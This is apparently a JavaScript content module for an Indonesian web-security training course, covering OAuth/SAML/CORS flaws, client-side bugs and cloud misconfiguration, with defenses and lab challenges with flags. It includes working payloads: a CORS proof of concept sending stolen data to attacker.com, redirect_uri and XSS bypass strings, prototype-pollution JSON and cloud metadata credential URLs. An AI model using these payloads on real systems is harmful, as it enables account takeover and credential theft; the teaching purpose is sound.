export const deep = [
  {
    id: 'oauth-sso',
    group: 'Level Expert',
    icon: '🎟️',
    navTitle: 'OAuth / SSO / CORS',
    title: 'OAuth, SSO/SAML & CORS Misconfiguration',
    subtitle: 'Membobol alur "Login with Google/GitHub" dan berbagi-data lintas-origin — sarang account takeover.',
    level: 'expert',
    blocks: [
      { type: 'p', text: 'Hampir semua aplikasi modern memakai **OAuth** ("Login dengan Google/GitHub"), **SSO/SAML** (login korporat), dan **CORS** (berbagi data antar-origin). Ketiganya rumit, banyak langkah, dan penuh asumsi implisit — tempat subur untuk **account takeover**. Bug di sini bernilai tinggi karena satu kesalahan bisa membobol semua akun.' },

      { type: 'h', text: 'Mengenal alur OAuth (Authorization Code)' },
      { type: 'p', text: 'Pahami dulu alur normalnya, karena setiap serangan menyerang satu langkah spesifik:' },
      { type: 'olist', items: [
        'App mengarahkan browser ke provider: `/authorize?client_id=...&redirect_uri=...&scope=...&state=...`.',
        'User setuju, provider redirect balik ke `redirect_uri?code=XYZ&state=...`.',
        'App menukar `code` ke provider untuk mendapat **access token** (server-to-server).',
        'App memakai token untuk mengambil profil user, lalu membuat/menautkan akun.',
      ]},

      { type: 'h', text: 'Serangan #1 — redirect_uri lemah (paling umum)' },
      { type: 'p', text: 'Kalau provider/app tidak memvalidasi `redirect_uri` secara **ketat (exact match)**, attacker mengarahkan `code` korban ke server sendiri lalu menukarnya = ATO.' },
      { type: 'code', lang: 'text', code: `# redirect_uri sah:
https://app.com/callback

# Coba variasi yang mungkin lolos validasi longgar:
https://app.com/callback/../redirect?u=evil.com   # path traversal
https://app.com.evil.com/callback                  # suffix trik
https://app.com@evil.com/callback                  # userinfo trik
https://evil.com/callback                          # kalau hanya cek "berisi"
https://app.com/callback?next=https://evil.com     # open redirect ter-chain

# Kombinasi klasik: OAuth + open redirect di dalam app =
# code bocor ke attacker walau redirect_uri "sesuai domain".` },
      { type: 'callout', variant: 'tip', text: 'Cari **open redirect** di dalam app target lebih dulu. Digabung dengan `redirect_uri` yang hanya memvalidasi domain (bukan path penuh), open redirect mengubah bug "ringan" menjadi pencurian `code` = account takeover penuh.' },

      { type: 'h', text: 'Serangan #2 — parameter state hilang → CSRF login' },
      { type: 'p', text: 'Parameter `state` adalah anti-CSRF untuk OAuth. Kalau app tidak mengirim/memvalidasinya, attacker bisa menautkan **akun korban ke identitas OAuth attacker** (login CSRF / account hijack).' },
      { type: 'list', items: [
        'Hapus `state` dari request — apakah alur tetap diterima? Berarti tak divalidasi.',
        'Pakai `code` dari sesi attacker, kirim ke browser korban → korban login sebagai attacker (pre-account-takeover).',
        'Untuk fitur "link account", CSRF menautkan identitas attacker ke akun korban.',
      ]},

      { type: 'h', text: 'Serangan #3 — pencurian & penyalahgunaan token' },
      { type: 'list', items: [
        '**code/token bocor di Referer**: halaman callback memuat resource pihak ketiga → `code` bocor via header `Referer`.',
        '**Token substitution / audience confusion**: token yang diterbitkan untuk app lain diterima app target (tidak cek `aud`/`azp`).',
        '**Scope upgrade**: minta scope lebih luas dari yang seharusnya; cek apakah consent mem-filter.',
        '**access_token via implicit flow** bocor di URL fragment (`#access_token=`) — tersimpan di history/log.',
      ]},

      { type: 'h', text: 'SAML (SSO korporat)' },
      { type: 'p', text: 'SAML memakai assertion XML bertanda tangan digital. Kelemahan bertumpu pada **verifikasi signature** dan parsing XML — kerabat dekat XXE.' },
      { type: 'code', lang: 'xml', code: `<!-- XML Signature Wrapping (XSW): sisipkan assertion palsu -->
<!-- di posisi yang diproses app tapi tidak ikut diverifikasi signature -->
<Response>
  <Assertion ID="evil">           <!-- diproses app: NameID=admin -->
    <Subject><NameID>admin@corp.com</NameID></Subject>
  </Assertion>
  <Assertion ID="asli">...</Assertion>  <!-- yang bertanda tangan sah -->
</Response>

<!-- Cek juga: signature exclusion (hapus <Signature> — tetap diterima?),
     algoritma "none", dan comment injection: admin@corp<!--x-->.com -->` },
      { type: 'callout', variant: 'warn', text: 'SAML rumit — pakai **SAML Raider** (ekstensi Burp) untuk memanipulasi assertion & menguji XSW secara terstruktur. Buktikan dengan menaikkan diri ke akun uji milikmu, bukan akun korban nyata.' },

      { type: 'h', text: 'CORS Misconfiguration' },
      { type: 'p', text: 'CORS mengatur origin mana yang boleh membaca respons lewat JavaScript. Konfigurasi longgar membocorkan data sensitif ke origin attacker. Kunci: kombinasi `Access-Control-Allow-Origin` (ACAO) yang memantulkan origin **plus** `Access-Control-Allow-Credentials: true`.' },
      { type: 'code', lang: 'http', code: `# Uji: kirim Origin attacker, lihat apakah dipantulkan
GET /api/me HTTP/1.1
Host: target.com
Origin: https://evil.com
Cookie: session=korban

# RENTAN jika respons berisi:
Access-Control-Allow-Origin: https://evil.com     <- memantulkan!
Access-Control-Allow-Credentials: true            <- ikut kredensial!

# Variasi bypass validasi origin yang naif:
Origin: https://target.com.evil.com    # suffix
Origin: https://eviltarget.com         # substring "target.com"
Origin: null                           # ACAO: null sering di-allowlist
Origin: http://sub.target.com          # subdomain diambil-alih -> XSS -> CORS` },
      { type: 'code', lang: 'javascript', code: `// PoC eksfiltrasi (jalankan di origin milikmu, target ke AKUN UJI sendiri):
fetch('https://target.com/api/me', { credentials: 'include' })
  .then(r => r.text())
  .then(d => new Image().src = 'https://attacker.com/leak?d=' + btoa(d));
// Membuktikan origin lain bisa membaca data terautentikasi korban.` },

      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        '**OAuth**: exact-match `redirect_uri` (termasuk path), wajibkan & validasi `state`, jangan pakai implicit flow, gunakan PKCE.',
        '**Token**: verifikasi `aud`/`iss`, jangan taruh token di URL, batasi scope minimal.',
        '**SAML**: verifikasi signature atas elemen yang benar-benar diproses, tolak assertion tanpa signature, matikan DOCTYPE.',
        '**CORS**: jangan pantulkan `Origin` sembarangan; kalau butuh credentials, pakai allowlist eksplisit, jangan pernah `ACAO: *` + credentials, jangan izinkan `null`.',
      ]},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — OAuth 2.0 vulnerabilities](https://portswigger.net/web-security/oauth)',
        '[PortSwigger — SAML & XML Signature Wrapping](https://portswigger.net/web-security/saml)',
        '[PortSwigger — CORS](https://portswigger.net/web-security/cors)',
        '[OAuth 2.0 Security Best Current Practice (RFC 9700)](https://datatracker.ietf.org/doc/html/rfc9700)',
      ]},
      { type: 'h', text: 'Latihan — open redirect → curi OAuth code' },
      { type: 'challenge', challenge: {
        kind: 'redirect',
        id: 'ch-oauth-redirect',
        diff: 'expert',
        title: 'Belokkan korban keluar dari domain tepercaya',
        prompt: 'Setelah login, aplikasi mengarahkan ke ?next= tanpa validasi. Buat ia mengarahkan korban ke domain eksternal yang kamu kontrol.',
        hint: 'Coba //evil.com (protocol-relative, sering lolos) atau https://evil.com.',
        flag: 'BHA{oauth_open_redirect_ato}',
        explain: 'Redirect ke domain eksternal + redirect_uri yang hanya mengecek domain = code OAuth bocor ke attacker = ATO. Pertahanan: exact-match redirect_uri + allowlist tujuan redirect.',
      }},
    ],
  },
  {
    id: 'client-side-deep',
    group: 'Level Expert',
    icon: '🧷',
    navTitle: 'Client-Side Deep Dive',
    title: 'Client-Side Mendalam: Prototype Pollution, DOM Clobbering, mXSS & CSP Bypass',
    subtitle: 'Kelas bug JavaScript modern yang menembus aplikasi "yang katanya sudah aman".',
    level: 'expert',
    blocks: [
      { type: 'p', text: 'Aplikasi modern menjalankan banyak logika di **browser** (SPA React/Vue/Angular). Ini membuka kelas bug client-side yang scanner sering lewatkan dan yang menembus pertahanan seperti CSP. Semuanya bermuara pada satu tema: **data yang dikontrol attacker mengubah perilaku kode client**.' },

      { type: 'h', text: 'Prototype Pollution' },
      { type: 'p', text: 'Di JavaScript, hampir semua objek mewarisi dari `Object.prototype`. Kalau attacker bisa menulis ke properti `__proto__`, ia menyuntikkan properti ke **semua objek** aplikasi — mengubah alur logika, memicu XSS, bahkan RCE di Node.js.' },
      { type: 'code', lang: 'javascript', code: `// Sumber umum: merge/clone rekursif, parsing query string, JSON.parse
// tanpa proteksi terhadap kunci __proto__.

// Payload lewat query string (client-side PP):
?__proto__[foo]=bar
?constructor[prototype][foo]=bar

// Payload lewat JSON body (server/Node PP):
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}

// Deteksi cepat di console browser:
Object.prototype.polluted           // undefined = belum
// ...kirim payload...
({}).polluted === 'yes'             // true = POLLUTED

// Eskalasi: cari "gadget" — kode yang membaca properti yang bisa
// kita kotori, mis. options.template, config.transport, dll.` },
      { type: 'callout', variant: 'tip', text: 'Gunakan ekstensi Burp **DOM Invader** (bawaan Burp) — ia otomatis menemukan sumber prototype pollution client-side dan gadget yang bisa dieskalasi ke XSS. Sangat mempercepat riset.' },

      { type: 'h', text: 'DOM Clobbering' },
      { type: 'p', text: 'Ketika CSP memblok inline script, attacker yang bisa menyuntik **HTML** (tanpa script) masih bisa menyerang: elemen HTML dengan `id`/`name` tertentu menimpa variabel global JavaScript. `document.getElementById` implisit membuat elemen dapat diakses sebagai properti global.' },
      { type: 'code', lang: 'html', code: `<!-- Kode rentan: if (window.config) use(window.config.url) -->
<!-- Attacker "meng-clobber" window.config lewat HTML biasa: -->
<a id="config"><a id="config" name="url" href="javascript:alert(1)">

<!-- Menimpa properti bertingkat via <form>/<input> dan name: -->
<form id="x"><input name="y" value="clobbered"></form>
<!-- x.y sekarang bisa dikontrol lewat markup, bukan script -->

<!-- Berguna saat sanitizer mengizinkan tag/atribut tapi memblok <script>. -->` },

      { type: 'h', text: 'Mutation XSS (mXSS)' },
      { type: 'p', text: 'Sanitizer membersihkan HTML sebagai string, lalu browser **memparse ulang** saat dimasukkan ke DOM (`innerHTML`). Kalau parsing browser "memutasi" markup menjadi bentuk berbeda, payload yang tadinya aman bisa menjadi berbahaya setelah mutasi — melewati sanitizer.' },
      { type: 'code', lang: 'html', code: `# Contoh konteks yang memicu re-parsing tak terduga:
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

# Di dalam konteks tabel/SVG/MathML, browser memindahkan node
# sehingga atribut "mati" menjadi tag hidup setelah normalisasi.

# Inti mXSS: input -> sanitize (lolos) -> innerHTML -> browser
# menormalisasi -> muncul elemen/atribut baru yang eksekusi.
# Target favorit: DOMPurify versi lama, editor rich-text.` },
      { type: 'callout', variant: 'warn', text: 'mXSS itu spesialistik dan bergantung versi browser/sanitizer. Cara praktis: uji sanitizer target dengan payload mXSS yang dikenal (arsip riset Cure53/Masato Kinugawa), dan selalu buktikan dengan `alert(document.domain)` di lab.' },

      { type: 'h', text: 'CSP Bypass' },
      { type: 'p', text: 'Content-Security-Policy membatasi sumber script. Tapi CSP yang ditulis longgar bisa dilewati. Analisis policy-nya dulu (header `Content-Security-Policy`), lalu cari celah:' },
      { type: 'table', headers: ['Kelemahan CSP', 'Cara dilewati'], rows: [
        ["'unsafe-inline'", 'Inline script diizinkan → XSS biasa langsung jalan'],
        ["'unsafe-eval'", 'Gadget berbasis eval (mis. AngularJS sandbox escape)'],
        ['Whitelist domain CDN', 'JSONP endpoint / library rentan di domain yang di-allow'],
        ['Wildcard / self longgar', 'Upload file JS ke origin sendiri lalu panggil'],
        ['Tanpa base-uri / object-src', 'Injeksi <base> atau <object> untuk membajak path script'],
        ['Nonce bocor / dapat ditebak', 'Reuse nonce untuk menjalankan script attacker'],
      ]},
      { type: 'code', lang: 'text', code: `# Cek policy dengan evaluator (Google CSP Evaluator) untuk temukan
# domain berbahaya di whitelist. Contoh bypass JSONP klasik:
<script src="https://allowed-cdn.com/jsonp?callback=alert(document.domain)"></script>

# Kalau ada 'strict-dynamic' + nonce, cari script yang membuat
# script lain (script gadget) yang mewarisi kepercayaan.` },

      { type: 'h', text: 'postMessage & Cross-Origin Leaks' },
      { type: 'list', items: [
        '**Listener tanpa cek origin**: `window.addEventListener("message", e => eval(e.data))` → XSS lintas-origin.',
        '**Tujuan `*`**: `postMessage(secret, "*")` mengirim data sensitif ke origin mana pun (iframe attacker).',
        '**PostMessage → DOM sink**: data pesan mengalir ke `innerHTML`/`location` tanpa validasi.',
      ]},

      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        '**Prototype pollution**: tolak kunci `__proto__`/`constructor`/`prototype`, pakai `Map`/`Object.create(null)`, `Object.freeze(Object.prototype)`.',
        '**DOM clobbering / mXSS**: sanitizer tepercaya & terbaru (DOMPurify), hindari `innerHTML` dengan data user.',
        '**CSP**: `strict-dynamic` + nonce, tanpa `unsafe-inline`/`unsafe-eval`, set `base-uri` & `object-src none`, whitelist seminimal mungkin.',
        '**postMessage**: selalu verifikasi `event.origin` dan targetOrigin eksplisit (bukan `*`).',
      ]},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — Prototype Pollution](https://portswigger.net/web-security/prototype-pollution)',
        '[PortSwigger — DOM Clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering)',
        '[PortSwigger — CSP bypass & DOM Invader](https://portswigger.net/burp/documentation/desktop/tools/dom-invader)',
        '[Cure53 — DOMPurify & mXSS research](https://cure53.de/fp170.pdf)',
        '[Google CSP Evaluator](https://csp-evaluator.withgoogle.com/)',
      ]},
      { type: 'h', text: 'Latihan — prototype pollution' },
      { type: 'challenge', challenge: {
        kind: 'protopollution',
        id: 'ch-proto-csd',
        diff: 'expert',
        title: 'Cemari Object.prototype lewat merge',
        prompt: 'Endpoint menggabungkan JSON-mu ke objek konfigurasi secara rekursif (merge) tanpa memblok kunci __proto__. Cemari prototype.',
        hint: 'Kirim {"__proto__": {"isAdmin": true}} — atau lewat "constructor":{"prototype":{...}}.',
        flag: 'BHA{prototype_pollution_gadget}',
        explain: 'Kunci __proto__ mencemari Object.prototype → setiap objek mewarisi gadget → auth bypass / RCE. Pertahanan: blok __proto__/constructor, Object.create(null), Map, Object.freeze.',
      }},
    ],
  },
  {
    id: 'takeover-cloud',
    group: 'Level Expert',
    icon: '☁️',
    navTitle: 'Takeover & Cloud Misconfig',
    title: 'Subdomain Takeover & Salah Konfigurasi Cloud',
    subtitle: 'Mengklaim aset yang ditinggalkan dan menembus kesalahan konfigurasi infrastruktur modern.',
    level: 'expert',
    blocks: [
      { type: 'p', text: 'Infrastruktur cloud membuat perusahaan menebar ratusan aset (subdomain, bucket, fungsi serverless) yang **mudah dilupakan**. Aset "yatim" ini adalah bug bernilai tinggi yang murni lahir dari recon teliti, bukan payload rumit.' },

      { type: 'h', text: 'Subdomain Takeover' },
      { type: 'p', text: 'Terjadi saat `sub.target.com` masih menunjuk (via DNS `CNAME`) ke layanan pihak ketiga (GitHub Pages, S3, Heroku, Azure) yang **sudah tidak dipakai/dihapus**. Attacker mendaftarkan ulang aset itu di layanan tersebut dan mengambil alih subdomain — memuat konten attacker di domain tepercaya (phishing, pencurian cookie, bypass CORS/OAuth).' },
      { type: 'code', lang: 'bash', code: `# 1. Kumpulkan subdomain (lihat modul Recon), lalu cek CNAME
subfinder -d target.com -silent | dnsx -cname -resp -silent

# 2. Cari "fingerprint" takeover: CNAME ke layanan + pesan error khas
#    mis. "There isn't a GitHub Pages site here",
#         "NoSuchBucket", "The specified bucket does not exist"
subzy run --targets subs.txt
nuclei -l subs.txt -t http/takeovers/

# 3. Konfirmasi manual sebelum klaim — cocokkan CNAME + halaman error.
#    Bukti PoC: daftarkan resource, tampilkan file penanda unik
#    (mis. /pentest-poc.txt milikmu), lalu laporkan. JANGAN
#    dipakai untuk phishing pengguna nyata.` },
      { type: 'callout', variant: 'danger', text: 'Setelah mengklaim subdomain, **hanya** taruh file penanda tak berbahaya sebagai bukti (mis. teks berisi username HackerOne-mu). Menyajikan konten menipu ke pengunjung nyata = melewati batas riset menjadi penyalahgunaan. Serahkan aset kembali setelah triase.' },

      { type: 'h', text: 'Object Storage terbuka (S3/GCS/Azure Blob)' },
      { type: 'p', text: 'Bucket penyimpanan yang salah izin membocorkan (atau menerima) file. Temukan nama bucket dari JS, source, atau tebakan pola (`target-assets`, `target-backups`, `target-prod`).' },
      { type: 'code', lang: 'bash', code: `# Cek akses baca/list (AWS S3)
aws s3 ls s3://target-backups --no-sign-request
curl https://target-backups.s3.amazonaws.com/

# Cek WRITE (paling berdampak — bisa timpa aset yang disajikan situs):
aws s3 cp poc.txt s3://target-backups/poc.txt --no-sign-request

# GCS & Azure setara:
curl https://storage.googleapis.com/target-backups/
curl https://target.blob.core.windows.net/backups?comp=list&restype=container

# Buktikan minimal: list isi + baca 1 file non-sensitif ATAU tulis
# 1 file penanda. Jangan unduh massal data pengguna.` },

      { type: 'h', text: 'Metadata & IAM (chain dari SSRF)' },
      { type: 'p', text: 'Bila kamu menemukan **SSRF** (lihat modul SSRF), langkah eskalasi cloud-nya adalah endpoint metadata — sumber kredensial IAM sementara. Ini sering jalur dari "medium" ke "critical".' },
      { type: 'code', lang: 'text', code: `# AWS (utamakan buktikan cukup untuk report; IMDSv2 butuh token)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/dynamic/instance-identity/document

# GCP (butuh header khusus)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
    Header: Metadata-Flavor: Google

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
    Header: Metadata: true

# Untuk PoC: tunjukkan kamu bisa MEMBACA respons metadata.
# JANGAN gunakan kredensial IAM yang bocor untuk mengakses akun cloud.` },

      { type: 'h', text: 'Salah konfigurasi umum lain' },
      { type: 'table', headers: ['Aset', 'Yang dicari'], rows: [
        ['Dangling DNS', 'A/CNAME ke IP/host yang tak lagi dimiliki target'],
        ['CI/CD & Git', '.git/ terekspos, token CI di log build publik'],
        ['Serverless', 'Endpoint Lambda/Cloud Function tanpa auth'],
        ['Kubernetes', 'Dashboard/kubelet (10250), etcd terbuka'],
        ['Docker registry', 'Registry/API Docker (2375) tanpa autentikasi'],
        ['Env & secret', '.env, config.json, key di repo/artefak publik'],
      ]},

      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        'Proses **deprovisioning**: hapus record DNS saat mematikan layanan (cegah dangling/takeover).',
        'Inventaris aset & pemindaian takeover berkala (aset baru = risiko baru).',
        'Storage: default private, blokir akses publik di level akun, audit izin.',
        'Cloud: IMDSv2 wajib, IAM least-privilege, rotasi kredensial, jangan taruh secret di repo/JS.',
      ]},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[can-i-take-over-xyz — fingerprint takeover](https://github.com/EdOverflow/can-i-take-over-xyz)',
        '[subzy](https://github.com/PentestPad/subzy) · [nuclei takeover templates](https://github.com/projectdiscovery/nuclei-templates)',
        '[HackTricks — Cloud Security](https://cloud.hacktricks.wiki/)',
        '[Assetnote — riset recon & cloud](https://blog.assetnote.io/)',
      ]},
      { type: 'divider' },
      { type: 'callout', variant: 'danger', text: 'Aset cloud yang terbuka menggoda untuk digali dalam-dalam. Batas etikanya tegas: **buktikan akses dengan penanda minimal, jangan pernah eksfiltrasi data pengguna nyata atau memakai kredensial yang bocor.** Hanya uji dalam scope program yang mengizinkanmu.' },
      { type: 'h', text: 'Latihan — chain SSRF ke metadata' },
      { type: 'challenge', challenge: {
        kind: 'ssrf',
        id: 'ch-ssrf-cloud',
        diff: 'expert',
        title: 'Eskalasi SSRF → kredensial IAM',
        prompt: 'Kamu menemukan SSRF. Langkah eskalasi cloud-nya: arahkan server ke endpoint metadata untuk membocorkan kredensial IAM sementara.',
        hint: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/ (AWS).',
        flag: 'BHA{ssrf_chain_imds_iam}',
        explain: 'SSRF → IMDS (169.254.169.254) = kredensial IAM sementara = eskalasi medium→critical. Pertahanan: IMDSv2 (butuh token PUT), blokir 169.254.0.0/16 & RFC1918.',
      }},
    ],
  },
]
